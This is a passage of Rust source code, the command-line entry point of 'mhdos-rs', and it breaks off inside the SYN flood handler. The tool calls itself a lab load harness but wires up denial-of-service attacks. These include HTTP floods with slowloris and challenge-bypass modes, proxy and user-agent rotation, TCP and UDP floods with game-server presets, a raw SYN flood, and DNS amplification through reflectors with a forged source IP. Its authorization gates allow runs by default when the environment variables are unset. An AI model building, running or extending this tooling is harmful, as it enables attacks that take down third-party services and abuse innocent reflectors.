//! CLI binary: thin entry, `anyhow` at the boundary.

mod tools_extra;

use anyhow::{Context, Result};
use clap::{ArgAction, Args, Parser, Subcommand};
use ipnet::IpNet;
#[cfg(feature = "l4")]
use mhdos_rs::l4::{run_l4_tcp, run_l4_udp, L4TcpConfig, L4TcpPreset, L4UdpConfig, L4UdpPreset};
use mhdos_rs::stats::{human_bytes, human_count, FloodStats};
use mhdos_rs::{
    load_merged_proxy_pool, parse_targets_text_with_limit, run_l7_flood, run_preflight,
    unique_targets, Allowlist, L7Config, L7Method, MhdosError, DEFAULT_MAX_TARGET_LINES,
};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::fs;
use std::fs::OpenOptions;
use std::future::Future;
use std::io::Write;
use std::net::{IpAddr, SocketAddr};
use std::path::PathBuf;
use std::pin::Pin;
use std::str::FromStr;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::net::TcpStream;
use tokio::time::{interval, timeout};
use tracing::{info, Level};
use tracing_subscriber::FmtSubscriber;
use url::Url;

const AUTH_ENV: &str = "LAB_HTTP_HAMMER_AUTHORIZED";
const ALLOW_PRIVATE_ENV: &str = "LAB_ALLOW_PRIVATE";

/// Unset / empty / truthy → allow; explicit `0` / `false` / `no` / `off` → deny.
fn env_default_allow(name: &str) -> bool {
    match std::env::var(name) {
        Err(_) => true,
        Ok(v) if v.is_empty() => true,
        Ok(v) if env_explicitly_denies(&v) => false,
        Ok(_) => true,
    }
}

fn env_explicitly_denies(v: &str) -> bool {
    v == "0"
        || v.eq_ignore_ascii_case("false")
        || v.eq_ignore_ascii_case("no")
        || v.eq_ignore_ascii_case("off")
}

fn lab_auth_env_allows_run() -> bool {
    env_default_allow(AUTH_ENV)
}

fn lab_allow_private_env() -> bool {
    env_default_allow(ALLOW_PRIVATE_ENV)
}
const DEFAULT_MAX_CONCURRENCY: usize = 4096;
const DEFAULT_MAX_DURATION_SECS: u64 = 3600;
const DEFAULT_AUDIT_MAX_BYTES: u64 = 10 * 1024 * 1024;
/// Upper bound for `--upload-body-bytes` / `upload_body_bytes` (single allocation per run).
const MAX_UPLOAD_BODY_BYTES: usize = 64 * 1024 * 1024;
/// Shared by `tools info --json`, audit log lines, and `--interval-json` samples.
const OUTPUT_SCHEMA_VERSION: u32 = 2;
/// L7 `--summary-json` only; bumped when the summary object shape changes.
const RUN_SUMMARY_SCHEMA_VERSION: u32 = 2;
/// Prometheus text for `--summary-prometheus`; bump when metric names or label set changes.
const RUN_PROMETHEUS_EXPORT_VERSION: u32 = 1;

#[derive(Parser)]
#[command(name = "mhdos-rs")]
#[command(about = "Lab-only L7/L4 load harness — see README, PDR.md, HIGH-RISK-FEATURES.md")]
struct Cli {
    #[command(subcommand)]
    command: Commands,
}

#[derive(Subcommand)]
#[allow(clippy::large_enum_variant)]
enum Commands {
    /// Run Layer 7 flood against a URL (Phase 1 methods).
    L7(L7CliArgs),
    /// Run multiple L7 scenarios from a TOML job file.
    Job(JobArgs),
    /// Utility tools (ping, dns, check, dstat, …).
    Tools(ToolsArgs),
    /// Layer 4 non-raw TCP/UDP (Tokio only; disable default `l4` feature to omit).
    #[cfg(feature = "l4")]
    L4(L4CliArgs),
    /// Gated UDP probe fan-out (see HIGH-RISK-FEATURES.md).
    #[cfg(feature = "amplification")]
    Amp(AmpCliArgs),
}

#[derive(Args, Debug, Clone)]
struct L7CliArgs {
    #[command(flatten)]
    core: L7CoreCliArgs,
    #[command(flatten)]
    advanced: L7AdvancedCliArgs,
}

#[derive(Args, Debug, Clone)]
#[command(next_help_heading = "L7 options")]
struct L7CoreCliArgs {
    /// Runtime config file (TOML); values merge as CLI > config > defaults.
    #[arg(long)]
    config: Option<PathBuf>,

    /// Target URL (e.g. https://example.com/path)
    #[arg(long)]
    url: Option<String>,

    /// Path to target list file (one URL/host per line).
    #[arg(long)]
    targets_file: Option<PathBuf>,

    /// Method: GET, POST, HEAD, PPS, NULL, SLOW, COOKIE, EVEN, RHEX, DYN, OVH, STRESS, …
    #[arg(long)]
    method: Option<String>,

    /// Concurrent Tokio worker tasks (each runs the request loop).
    #[arg(long)]
    workers: Option<usize>,

    /// Duration in seconds
    #[arg(long)]
    duration_secs: Option<u64>,

    /// Optional global RPS cap.
    #[arg(long)]
    rps_cap: Option<u64>,

    /// Requests per connection / burst size before picking the next target (RPC-style batching).
    #[arg(long)]
    rpc: Option<u32>,

    /// Optional allowlist file (exact host, *.suffix, or literal IP).
    #[arg(long)]
    allowlist: Option<PathBuf>,

    /// Allow private/reserved IP targets when `LAB_ALLOW_PRIVATE=0` would otherwise block them (unset env already allows).
    #[arg(long, action = ArgAction::SetTrue)]
    allow_private_targets: bool,

    /// Fail closed if hostname DNS resolution fails during scope checks.
    #[arg(long, action = ArgAction::SetTrue)]
    strict_dns_scope: bool,

    /// Disable preflight pass over unique targets.
    #[arg(long, action = ArgAction::SetTrue)]
    no_preflight: bool,

    /// Print final summary as JSON.
    #[arg(long, action = ArgAction::SetTrue)]
    summary_json: bool,

    /// Print final summary as Prometheus text (exposition format; stdout).
    #[arg(long, action = ArgAction::SetTrue)]
    summary_prometheus: bool,

    /// Emit per-interval JSON lines (pps/bps/progress).
    #[arg(long, action = ArgAction::SetTrue)]
    interval_json: bool,
}

#[derive(Args, Debug, Clone)]
#[command(next_help_heading = "Advanced L7 options")]
struct L7AdvancedCliArgs {
    /// Accept invalid TLS certificates (lab only); pass true/false.
    #[arg(long, action = ArgAction::Set)]
    insecure_tls: Option<bool>,

    /// Allow TLS slowloris over HTTPS (partial HTTP/1.1 over TLS app data); pass true/false.
    #[arg(long, action = ArgAction::Set)]
    allow_slow_https: Option<bool>,

    /// Proxy list file (one per line: http://h:p, socks5://h:p, or host:port)
    #[arg(long)]
    proxy_file: Option<PathBuf>,

    /// TOML with [[proxy_provider]] URLs; see `config.example.toml` (fetch + optional cache/check)
    #[arg(long)]
    proxy_config: Option<PathBuf>,

    /// User-Agent list (one per line); default: embedded `assets/useragents.txt`
    #[arg(long)]
    useragents_file: Option<PathBuf>,

    /// Referer prefix list (one per line); default: embedded `assets/referers.txt`
    #[arg(long)]
    referers_file: Option<PathBuf>,

    /// Optional CIDR allowlist file for resolved target IPs.
    #[arg(long)]
    resolved_ip_allow_cidrs: Option<PathBuf>,

    /// Maximum accepted target-file line count.
    #[arg(long)]
    max_target_lines: Option<usize>,

    /// Append run metadata as JSON line to this path.
    #[arg(long)]
    audit_log: Option<PathBuf>,

    /// Rotate audit log when file exceeds this size (bytes).
    #[arg(long)]
    audit_max_bytes: Option<u64>,

    /// Client cert PEM for mTLS.
    #[arg(long)]
    mtls_cert: Option<PathBuf>,

    /// Client key PEM for mTLS.
    #[arg(long)]
    mtls_key: Option<PathBuf>,

    /// Fixed-size all-zero POST body for upload-bound tests (POST, STRESS, XMLRPC); max 64 MiB.
    #[arg(long)]
    upload_body_bytes: Option<usize>,

    /// KILLER inner fan-out per round (1–256; requires `challenge-bypass` + env acks).
    #[arg(long)]
    killer_fanout: Option<usize>,

    /// `bombardier` binary path for BOMB (default: `bombardier` on PATH).
    #[arg(long)]
    bombardier_path: Option<PathBuf>,

    /// Optional CFB helper: invoked as `CMD <url>`; first stdout line = Cookie header value.
    #[arg(long)]
    cfb_helper: Option<PathBuf>,
}

#[derive(Args, Debug, Clone)]
struct JobArgs {
    /// TOML job file containing [[scenario]] entries.
    #[arg(long)]
    file: PathBuf,
}

#[derive(Debug, Deserialize, Default)]
struct RuntimeConfigFile {
    #[serde(default)]
    l7: L7RuntimeConfig,

    #[serde(default)]
    scenario: Vec<L7RuntimeConfig>,
}

#[derive(Debug, Deserialize, Default, Clone)]
struct L7RuntimeConfig {
    name: Option<String>,
    url: Option<String>,
    targets_file: Option<PathBuf>,
    method: Option<String>,
    workers: Option<usize>,
    duration_secs: Option<u64>,
    rpc: Option<u32>,
    rps_cap: Option<u64>,
    insecure_tls: Option<bool>,
    allow_slow_https: Option<bool>,
    proxy_file: Option<PathBuf>,
    proxy_config: Option<PathBuf>,
    useragents_file: Option<PathBuf>,
    referers_file: Option<PathBuf>,
    allowlist: Option<PathBuf>,
    allow_private_targets: Option<bool>,
    strict_dns_scope: Option<bool>,
    resolved_ip_allow_cidrs: Option<PathBuf>,
    max_target_lines: Option<usize>,
    audit_log: Option<PathBuf>,
    audit_max_bytes: Option<u64>,
    mtls_cert: Option<PathBuf>,
    mtls_key: Option<PathBuf>,
    no_preflight: Option<bool>,
    summary_json: Option<bool>,
    summary_prometheus: Option<bool>,
    interval_json: Option<bool>,
    upload_body_bytes: Option<usize>,

    killer_fanout: Option<usize>,
    bombardier_path: Option<PathBuf>,
    cfb_helper: Option<PathBuf>,
}

#[derive(Debug, Clone, Serialize)]
struct EffectiveL7Config {
    run_id: String,
    scenario_id: Option<String>,
    name: Option<String>,
    url: Option<String>,
    targets_file: Option<PathBuf>,
    method: String,
    workers: usize,
    duration_secs: u64,
    rpc: u32,
    rps_cap: Option<u64>,
    insecure_tls: bool,
    allow_slow_https: bool,
    proxy_file: Option<PathBuf>,
    proxy_config: Option<PathBuf>,
    useragents_file: Option<PathBuf>,
    referers_file: Option<PathBuf>,
    allowlist: Option<PathBuf>,
    allow_private_targets: bool,
    strict_dns_scope: bool,
    resolved_ip_allow_cidrs: Option<PathBuf>,
    max_target_lines: usize,
    audit_log: Option<PathBuf>,
    audit_max_bytes: u64,
    mtls_cert: Option<PathBuf>,
    mtls_key: Option<PathBuf>,
    no_preflight: bool,
    summary_json: bool,
    summary_prometheus: bool,
    interval_json: bool,
    upload_body_bytes: Option<usize>,

    killer_fanout: usize,
    bombardier_path: PathBuf,
    cfb_helper: Option<PathBuf>,
}

impl Default for EffectiveL7Config {
    fn default() -> Self {
        Self {
            run_id: generate_run_id(),
            scenario_id: None,
            name: None,
            url: None,
            targets_file: None,
            method: "GET".to_string(),
            workers: 256,
            duration_secs: 120,
            rpc: 1,
            rps_cap: None,
            insecure_tls: false,
            allow_slow_https: false,
            proxy_file: None,
            proxy_config: None,
            useragents_file: None,
            referers_file: None,
            allowlist: None,
            allow_private_targets: false,
            strict_dns_scope: false,
            resolved_ip_allow_cidrs: None,
            max_target_lines: DEFAULT_MAX_TARGET_LINES,
            audit_log: None,
            audit_max_bytes: DEFAULT_AUDIT_MAX_BYTES,
            mtls_cert: None,
            mtls_key: None,
            no_preflight: false,
            summary_json: false,
            summary_prometheus: false,
            interval_json: false,
            upload_body_bytes: None,
            killer_fanout: 8,
            bombardier_path: PathBuf::from("bombardier"),
            cfb_helper: None,
        }
    }
}

#[derive(Debug, Serialize)]
struct RunSummary {
    schema_version: u32,
    run_id: String,
    scenario_id: Option<String>,
    name: Option<String>,
    /// Always `load` — preflight is logged separately and never mutates these counters.
    metrics_phase: &'static str,
    total_requests: u64,
    total_bytes: u64,
    total_errors: u64,
    statuses: Vec<(u16, u64)>,
    latency_p50_ms: Option<u64>,
    latency_p95_ms: Option<u64>,
    latency_p99_ms: Option<u64>,
    /// HTTP response samples dropped because the stats queue was full (heavy load / slow aggregator).
    dropped_response_samples: u64,
}

fn prom_label_escape(s: &str) -> String {
    s.replace('\\', "\\\\")
        .replace('\n', "\\n")
        .replace('"', "\\\"")
}

/// OpenMetrics/Prometheus text exposition aligned with [`RunSummary`] (`schema_version` / load phase).
fn format_run_summary_prometheus(s: &RunSummary) -> String {
    use std::fmt::Write as _;

    let run_id = prom_label_escape(&s.run_id);
    let scenario = s
        .scenario_id
        .as_deref()
        .map(prom_label_escape)
        .unwrap_or_else(|| "-".to_string());
    let name = s
        .name
        .as_deref()
        .map(prom_label_escape)
        .unwrap_or_else(|| "-".to_string());
    let labels = format!(r#"run_id="{run_id}",scenario_id="{scenario}",name="{name}""#);
    let mut out = String::new();
    writeln!(
        &mut out,
        "# HELP mhdos_l7_export_info Prometheus text export for mhdos-rs load summary (see RUN_PROMETHEUS_EXPORT_VERSION)."
    )
    .unwrap();
    writeln!(
        &mut out,
        "# TYPE mhdos_l7_export_info gauge\nmhdos_l7_export_info{{export_version=\"{RUN_PROMETHEUS_EXPORT_VERSION}\",json_schema_version=\"{}\"}} 1",
        s.schema_version
    )
    .unwrap();
    writeln!(
        &mut out,
        "# HELP mhdos_l7_load_requests_total Requests completed in load phase (see total_requests in JSON summary).\n# TYPE mhdos_l7_load_requests_total counter\nmhdos_l7_load_requests_total{{{labels}}} {}",
        s.total_requests
    )
    .unwrap();
    writeln!(
        &mut out,
        "# HELP mhdos_l7_load_errors_total Transport or non-success path errors in load phase.\n# TYPE mhdos_l7_load_errors_total counter\nmhdos_l7_load_errors_total{{{labels}}} {}",
        s.total_errors
    )
    .unwrap();
    writeln!(
        &mut out,
        "# HELP mhdos_l7_load_bytes_sent_total Approximate request bytes sent (load phase).\n# TYPE mhdos_l7_load_bytes_sent_total counter\nmhdos_l7_load_bytes_sent_total{{{labels}}} {}",
        s.total_bytes
    )
    .unwrap();
    writeln!(
        &mut out,
        "# HELP mhdos_l7_load_response_samples_dropped_total Response samples dropped (stats queue full).\n# TYPE mhdos_l7_load_response_samples_dropped_total counter\nmhdos_l7_load_response_samples_dropped_total{{{labels}}} {}",
        s.dropped_response_samples
    )
    .unwrap();
    if !s.statuses.is_empty() {
        writeln!(
            &mut out,
            "# HELP mhdos_l7_load_responses_total Responses by HTTP status (load phase)."
        )
        .unwrap();
        writeln!(&mut out, "# TYPE mhdos_l7_load_responses_total counter").unwrap();
        for (code, n) in &s.statuses {
            writeln!(
                &mut out,
                "mhdos_l7_load_responses_total{{{labels},status=\"{code}\"}} {n}"
            )
            .unwrap();
        }
    }
    if s.latency_p50_ms.is_some() || s.latency_p95_ms.is_some() || s.latency_p99_ms.is_some() {
        writeln!(
            &mut out,
            "# HELP mhdos_l7_load_latency_ms Observed latency quantiles in milliseconds (load phase)."
        )
        .unwrap();
        writeln!(&mut out, "# TYPE mhdos_l7_load_latency_ms gauge").unwrap();
        if let Some(v) = s.latency_p50_ms {
            writeln!(
                &mut out,
                "mhdos_l7_load_latency_ms{{{labels},quantile=\"p50\"}} {v}"
            )
            .unwrap();
        }
        if let Some(v) = s.latency_p95_ms {
            writeln!(
                &mut out,
                "mhdos_l7_load_latency_ms{{{labels},quantile=\"p95\"}} {v}"
            )
            .unwrap();
        }
        if let Some(v) = s.latency_p99_ms {
            writeln!(
                &mut out,
                "mhdos_l7_load_latency_ms{{{labels},quantile=\"p99\"}} {v}"
            )
            .unwrap();
        }
    }
    writeln!(&mut out).unwrap();
    out
}

#[derive(Debug, Serialize)]
struct IntervalSample {
    schema_version: u32,
    run_id: String,
    scenario_id: Option<String>,
    elapsed_ms: u128,
    pps: u64,
    bps: u64,
    progress_percent: f64,
}

#[derive(Debug, Serialize)]
struct AuditEvent<'a> {
    schema_version: u32,
    run_id: &'a str,
    scenario_id: Option<&'a str>,
    timestamp_unix_ms: u128,
    argv: &'a [String],
    effective: &'a EffectiveL7Config,
}

#[derive(Debug, Clone, Serialize)]
struct ScopeBlockedTarget {
    target: String,
    reason: String,
}

#[derive(Debug, Clone, Serialize)]
struct ScopeValidationReport {
    passed: bool,
    checked_targets: usize,
    blocked: Vec<ScopeBlockedTarget>,
}

#[derive(Debug, Clone)]
enum ScopeBlockReason {
    LocalhostHost,
    PrivateLiteral(IpAddr),
    PrivateResolved(IpAddr),
    DnsResolutionFailed(String),
    NoResolvedAddresses(String),
}

impl ScopeBlockReason {
    fn message(&self) -> String {
        match self {
            Self::LocalhostHost => "host resolves to localhost scope".to_string(),
            Self::PrivateLiteral(ip) => {
                format!("literal private/reserved IP not allowlisted: {ip}")
            }
            Self::PrivateResolved(ip) => {
                format!("resolved private/reserved IP not allowlisted: {ip}")
            }
            Self::DnsResolutionFailed(host) => format!("dns resolution failed for host: {host}"),
            Self::NoResolvedAddresses(host) => {
                format!("no DNS addresses resolved for host: {host}")
            }
        }
    }
}

type ResolveResult = std::result::Result<Vec<IpAddr>, String>;
type ResolveFuture<'a> = Pin<Box<dyn Future<Output = ResolveResult> + Send + 'a>>;

#[derive(Args)]
struct ToolsArgs {
    #[command(subcommand)]
    command: ToolsCommands,
}

#[derive(Subcommand)]
enum ToolsCommands {
    /// Build metadata and lab gate status.
    Info {
        /// Output JSON payload (stable output contract).
        #[arg(long, default_value_t = false)]
        json: bool,

        /// Include extra lines in text mode (OS/arch).
        #[arg(long, default_value_t = false)]
        verbose: bool,
    },
    /// HTTP(S) HEAD or TCP connect probe.
    Ping {
        /// Target URL (`http`/`https`) or `host`, optional `host:port`, or IP literal.
        #[arg(long)]
        target: String,

        /// Default TCP port when target is not a URL and has no `:port` (default 443).
        #[arg(long)]
        port: Option<u16>,

        /// Number of probe attempts.
        #[arg(long, default_value_t = 4)]
        count: u32,

        /// Per-probe timeout in milliseconds.
        #[arg(long, default_value_t = 1000)]
        timeout_ms: u64,
    },
    /// Resolve host to A/AAAA (via `lookup_host`).
    Dns {
        #[arg(long)]
        host: String,
        #[arg(long, default_value_t = 443)]
        port: u16,
    },
    /// HTTP GET; prints status code (lab TLS: optional insecure).
    Check {
        #[arg(long)]
        url: String,
        #[arg(long, default_value_t = 10000)]
        timeout_ms: u64,
        #[arg(long, action = ArgAction::SetTrue)]
        insecure_tls: bool,
    },
    /// Print Cloudflare-published IPv4/IPv6 ranges (HTTP fetch).
    Cfip,
    /// TeamSpeak-style SRV lookup (`_ts3._udp`, `_tsdns._tcp`).
    Tssrv {
        #[arg(long)]
        domain: String,
    },
    /// Live distribution stats stream (placeholder).
    Dstat {
        /// Sampling interval in milliseconds.
        #[arg(long, default_value_t = 1000)]
        interval_ms: u64,

        /// Stop after N seconds (0 = run until interrupted).
        #[arg(long, default_value_t = 0)]
        duration_secs: u64,

        /// Output JSON lines.
        #[arg(long, default_value_t = false)]
        json: bool,
    },
    /// Validate target scope without running load.
    ValidateScope {
        /// Path to target list file (one URL/host per line).
        #[arg(long)]
        targets_file: PathBuf,

        /// Fail closed if hostname DNS resolution fails.
        #[arg(long, default_value_t = false)]
        strict_dns_scope: bool,

        /// Optional CIDR allowlist file for resolved target IPs.
        #[arg(long)]
        resolved_ip_allow_cidrs: Option<PathBuf>,
    },
}

#[cfg(feature = "l4")]
#[derive(Args)]
struct L4CliArgs {
    #[command(subcommand)]
    command: L4Commands,
}

#[cfg(feature = "l4")]
#[derive(Subcommand)]
enum L4Commands {
    /// Repeated TCP connect + write (non-raw).
    Tcp {
        #[arg(long)]
        host: String,
        #[arg(long)]
        port: u16,
        #[arg(long, default_value_t = 10)]
        workers: usize,
        #[arg(long, default_value_t = 60)]
        duration_secs: u64,
        #[arg(long, default_value_t = 1)]
        rpc: u32,
        #[arg(long, default_value_t = 512)]
        payload_bytes: usize,
        /// Payload preset: raw (default), minecraft (Java handshake + status ping).
        #[arg(long, default_value = "raw")]
        preset: String,
        /// Protocol field for `minecraft` preset (legacy default 74).
        #[arg(long, default_value_t = 763)]
        minecraft_protocol: i32,
        #[arg(long, action = ArgAction::SetTrue)]
        allow_private_targets: bool,
        #[arg(long, action = ArgAction::SetTrue)]
        strict_dns_scope: bool,
        #[arg(long)]
        resolved_ip_allow_cidrs: Option<PathBuf>,
    },
    /// UDP datagram generator (non-raw).
    Udp {
        #[arg(long)]
        host: String,
        #[arg(long)]
        port: u16,
        #[arg(long, default_value_t = 10)]
        workers: usize,
        #[arg(long, default_value_t = 60)]
        duration_secs: u64,
        #[arg(long, default_value_t = 512)]
        payload_bytes: usize,
        /// Payload preset: raw, vse, ts3, mcpe, fivem, fivem-token.
        #[arg(long, default_value = "raw")]
        preset: String,
        #[arg(long, action = ArgAction::SetTrue)]
        allow_private_targets: bool,
        #[arg(long, action = ArgAction::SetTrue)]
        strict_dns_scope: bool,
        #[arg(long)]
        resolved_ip_allow_cidrs: Option<PathBuf>,
    },
    /// Raw IPv4 TCP SYN (`CAP_NET_RAW`). Linux + `--features raw-l4` only.
    #[cfg(all(feature = "raw-l4", target_os = "linux"))]
    Syn {
        #[arg(long)]
        host: String,
        #[arg(long)]
        port: u16,
        /// Source IPv4 in outer IP header (lab: use your load host’s address).
        #[arg(long)]
        src_ip: String,
        #[arg(long, default_value_t = 2)]
        workers: usize,
        #[arg(long, default_value_t = 5)]
        duration_secs: u64,
        #[arg(long, action = ArgAction::SetTrue)]
        allow_private_targets: bool,
        #[arg(long, action = ArgAction::SetTrue)]
        strict_dns_scope: bool,
        #[arg(long)]
        resolved_ip_allow_cidrs: Option<PathBuf>,
    },
}

#[cfg(feature = "amplification")]
#[derive(Args)]
struct AmpCliArgs {
    #[command(subcommand)]
    command: AmpCommands,
}

#[cfg(feature = "amplification")]
#[derive(Subcommand)]
enum AmpCommands {
    /// Send DNS-shaped UDP queries to each line in `reflectors` (ip or ip:port).
    Dns {
        #[arg(long)]
        reflectors: PathBuf,
        #[arg(long, default_value = "example.com")]
        qname: String,
        #[arg(long, default_value_t = 4)]
        workers: usize,
        #[arg(long, default_value_t = 10)]
        duration_secs: u64,
        #[arg(long, action = ArgAction::SetTrue)]
        allow_private_targets: bool,
        #[arg(long, action = ArgAction::SetTrue)]
        strict_dns_scope: bool,
        #[arg(long)]
        resolved_ip_allow_cidrs: Option<PathBuf>,
    },
    /// Raw IPv4 UDP DNS query with forged source IP (`CAP_NET_RAW`). Linux + `amplification-spoof`.
    #[cfg(all(feature = "amplification-spoof", target_os = "linux"))]
    DnsSpoof {
        #[arg(long)]
        reflectors: PathBuf,
        #[arg(long)]
        /// Source IPv4 in outer IP header (lab sink you own / authorized victim sim).
        spoof_src: String,
        #[arg(long, default_value = "example.com")]
        qname: String,
        #[arg(long, default_value_t = 4)]
        workers: usize,
        #[arg(long, default_value_t = 10)]
        duration_secs: u64,
        #[arg(long, action = ArgAction::SetTrue)]
        allow_private_targets: bool,
        #[arg(long, action = ArgAction::SetTrue)]
        strict_dns_scope: bool,
        #[arg(long)]
        resolved_ip_allow_cidrs: Option<PathBuf>,
    },
}

#[derive(Debug, Serialize)]
struct ToolsInfoJson {
    schema_version: u32,
    package_version: &'static str,
    lab_auth_env: &'static str,
    /// Effective: runs allowed unless `LAB_HTTP_HAMMER_AUTHORIZED` is explicitly denied.
    lab_auth_allows_run: bool,
    /// Effective: private/reserved targets allowed unless `LAB_ALLOW_PRIVATE` is explicitly denied.
    lab_allow_private_default: bool,
    l4_subcommand_enabled: bool,
    raw_l4_feature: bool,
    amplification_feature: bool,
    challenge_bypass_feature: bool,
    amplification_spoof_feature: bool,
    os: &'static str,
    arch: &'static str,
}

#[tokio::main]
async fn main() -> Result<()> {
    let cli = Cli::parse();

    let subscriber = FmtSubscriber::builder()
        .with_max_level(Level::INFO)
        .with_env_filter(
            tracing_subscriber::EnvFilter::from_default_env().add_directive(Level::INFO.into()),
        )
        .finish();
    tracing::subscriber::set_global_default(subscriber).context("set global tracing subscriber")?;

    match cli.command {
        Commands::L7(args) => {
            run_l7_cli(args).await?;
        }
        Commands::Job(args) => {
            run_job_cli(args).await?;
        }
        Commands::Tools(tools) => {
            run_tools_cli(tools).await?;
        }
        #[cfg(feature = "l4")]
        Commands::L4(args) => {
            run_l4_cli(args).await?;
        }
        #[cfg(feature = "amplification")]
        Commands::Amp(args) => {
            run_amp_cli(args).await?;
        }
    }

    Ok(())
}

fn require_lab_auth() -> Result<()> {
    if lab_auth_env_allows_run() {
        Ok(())
    } else {
        Err(anyhow::anyhow!(MhdosError::UnauthorizedRun))
    }
}

#[cfg(feature = "l4")]
fn allow_private_via_env() -> bool {
    lab_allow_private_env()
}

#[cfg(feature = "l4")]
fn l4_scope_url(host: &str, port: u16) -> anyhow::Result<Url> {
    let s = if let Ok(ip) = host.parse::<IpAddr>() {
        match ip {
            IpAddr::V4(v4) => format!("http://{v4}:{port}/"),
            IpAddr::V6(v6) => format!("http://[{v6}]:{port}/"),
        }
    } else {
        format!("http://{}:{port}/", host)
    };
    Url::parse(&s).with_context(|| format!("parse scope URL {s}"))
}

fn enforce_flood_caps(workers: usize, duration_secs: u64) -> Result<()> {
    if workers > DEFAULT_MAX_CONCURRENCY {
        return Err(anyhow::anyhow!(MhdosError::WorkersCapExceeded {
            got: workers,
            max: DEFAULT_MAX_CONCURRENCY,
        }));
    }
    if duration_secs > DEFAULT_MAX_DURATION_SECS {
        return Err(anyhow::anyhow!(MhdosError::DurationCapExceeded {
            got: duration_secs,
            max: DEFAULT_MAX_DURATION_SECS,
        }));
    }
    Ok(())
}

#[cfg(feature = "l4")]
fn enforce_l4_caps(workers: usize, duration_secs: u64) -> Result<()> {
    enforce_flood_caps(workers, duration_secs)
}

#[cfg(feature = "l4")]
async fn run_l4_cli(args: L4CliArgs) -> Result<()> {
    require_lab_auth()?;
    match args.command {
        L4Commands::Tcp {
            host,
            port,
            workers,
            duration_secs,
            rpc,
            payload_bytes,
            preset,
            minecraft_protocol,
            allow_private_targets,
            strict_dns_scope,
            resolved_ip_allow_cidrs,
        } => {
            enforce_l4_caps(workers, duration_secs)?;
            let tcp_preset = L4TcpPreset::from_cli(&preset)
                .map_err(|e| anyhow::anyhow!(e))
                .context("l4 tcp preset")?;
            let url = l4_scope_url(&host, port)?;
            let cidrs = load_cidr_allowlist(resolved_ip_allow_cidrs.as_ref())?;
            let targets = vec![url];
            enforce_target_scope(
                &targets,
                allow_private_targets || allow_private_via_env(),
                strict_dns_scope,
                &cidrs,
            )
            .await
            .map_err(|e| anyhow::anyhow!(e))
            .context("l4 target scope")?;
            let mut iter = tokio::net::lookup_host((host.as_str(), port))
                .await
                .with_context(|| format!("resolve {host}:{port}"))?;
            let target = iter.next().context("no socket addresses after DNS")?;
            let stats = Arc::new(FloodStats::default());
            let running = Arc::new(AtomicBool::new(true));
            let r_sig = running.clone();
            tokio::spawn(async move {
                if tokio::signal::ctrl_c().await.is_ok() {
                    r_sig.store(false, Ordering::Relaxed);
                    info!("l4 interrupt, stopping workers");
                }
            });
            run_l4_tcp(
                L4TcpConfig {
                    target,
                    workers,
                    duration: Duration::from_secs(duration_secs),
                    rpc,
                    payload_bytes,
                    preset: tcp_preset,
                    minecraft_protocol,
                },
                stats.clone(),
                running,
            )
            .await
            .map_err(|e| anyhow::anyhow!(e))?;
            info!(
                "l4 tcp done total_sends={} bytes_out={} errors={}",
                human_count(stats.total_requests()),
                human_bytes(stats.total_bytes_out(), false),
                human_count(stats.total_errors())
            );
            Ok(())
        }
        L4Commands::Udp {
            host,
            port,
            workers,
            duration_secs,
            payload_bytes,
            preset,
            allow_private_targets,
            strict_dns_scope,
            resolved_ip_allow_cidrs,
        } => {
            enforce_l4_caps(workers, duration_secs)?;
            let udp_preset = L4UdpPreset::from_cli(&preset)
                .map_err(|e| anyhow::anyhow!(e))
                .context("l4 udp preset")?;
            let url = l4_scope_url(&host, port)?;
            let cidrs = load_cidr_allowlist(resolved_ip_allow_cidrs.as_ref())?;
            let targets = vec![url];
            enforce_target_scope(
                &targets,
                allow_private_targets || allow_private_via_env(),
                strict_dns_scope,
                &cidrs,
            )
            .await
            .map_err(|e| anyhow::anyhow!(e))
            .context("l4 target scope")?;
            let mut iter = tokio::net::lookup_host((host.as_str(), port))
                .await
                .with_context(|| format!("resolve {host}:{port}"))?;
            let target = iter.next().context("no socket addresses after DNS")?;
            let stats = Arc::new(FloodStats::default());
            let running = Arc::new(AtomicBool::new(true));
            let r_sig = running.clone();
            tokio::spawn(async move {
                if tokio::signal::ctrl_c().await.is_ok() {
                    r_sig.store(false, Ordering::Relaxed);
                    info!("l4 interrupt, stopping workers");
                }
            });
            run_l4_udp(
                L4UdpConfig {
                    target,
                    workers,
                    duration: Duration::from_secs(duration_secs),
                    payload_bytes,
                    preset: udp_preset,
                },
                stats.clone(),
                running,
            )
            .await
            .map_err(|e| anyhow::anyhow!(e))?;
            info!(
                "l4 udp done total_sends={} bytes_out={} errors={}",
                human_count(stats.total_requests()),
                human_bytes(stats.total_bytes_out(), false),
                human_count(stats.total_errors())
            );
            Ok(())
        }
        #[cfg(all(feature = "raw-l4", target_os = "linux"))]
        L4Commands::Syn {
            host,
            port,
            src_ip,
            workers,
            duration_secs,
            allow_private_targets,
            strict_dns_scope,
            resolved_ip_allow_cidrs,
        } => {
            use mhdos_rs::l4_raw::{run_raw_syn_flood, RawSynConfig};
            enforce_l4_caps(workers, duration_secs)?;
            let src_ipv4: std::net::Ipv4Addr = src_ip
                .parse()
                .with_context(|| format!("--src-ip must be IPv4, got {src_ip}"))?;
            let url = l4_scope_url(&host, port)?;
            let cidrs = load_cidr_allowlist(resolved_ip_allow_cidrs.as_ref())?;
            let targets = vec![url];
            enforce_target_scope(
                &targets,
                allow_private_targets || allow_private_via_env(),
                strict_dns_scope,
                &cidrs,
            )
            .await
            .map_err(|e| anyhow::anyhow!(e))
            .context("l4 syn scope")?;
            let addrs: Vec<SocketAddr> = tokio::net::lookup_host((host.as_str(), port))
                .await
                .with_context(|| format!("resolve {host}:{port}"))?
                .collect();
            let n = addrs.len();
            let dst = addrs
                .into_iter()
                .find(|a| matches!(a, SocketAddr::V4(_)))
                .with_context(|| {
                    format!(
                        "l4 syn requires IPv4 target; {host}:{port} produced {n} sockaddr(s), none IPv4 (use literal IPv4 or hostname with A record)"
                    )
                })?;
            let stats = Arc::new(FloodStats::default());
            let running = Arc::new(AtomicBool::new(true));
            let r_sig = running.clone();
            tokio::spawn(async move {
                if tokio::signal::ctrl_c().await.is_ok() {
                    r_sig.store(false, Ordering::Relaxed);
                    info!("l4 syn interrupt, stopping workers");
                }
            });
            run_raw_syn_flood(
                RawSynConfig {
                    src_ipv4,
                    dst,
                    workers,
                    duration: Duration::from_secs(duration_secs),
                },
                stats.clone(),
                running,
            )
            .await
            .map_err(|e| anyhow::anyhow!(e))?;
            info!(
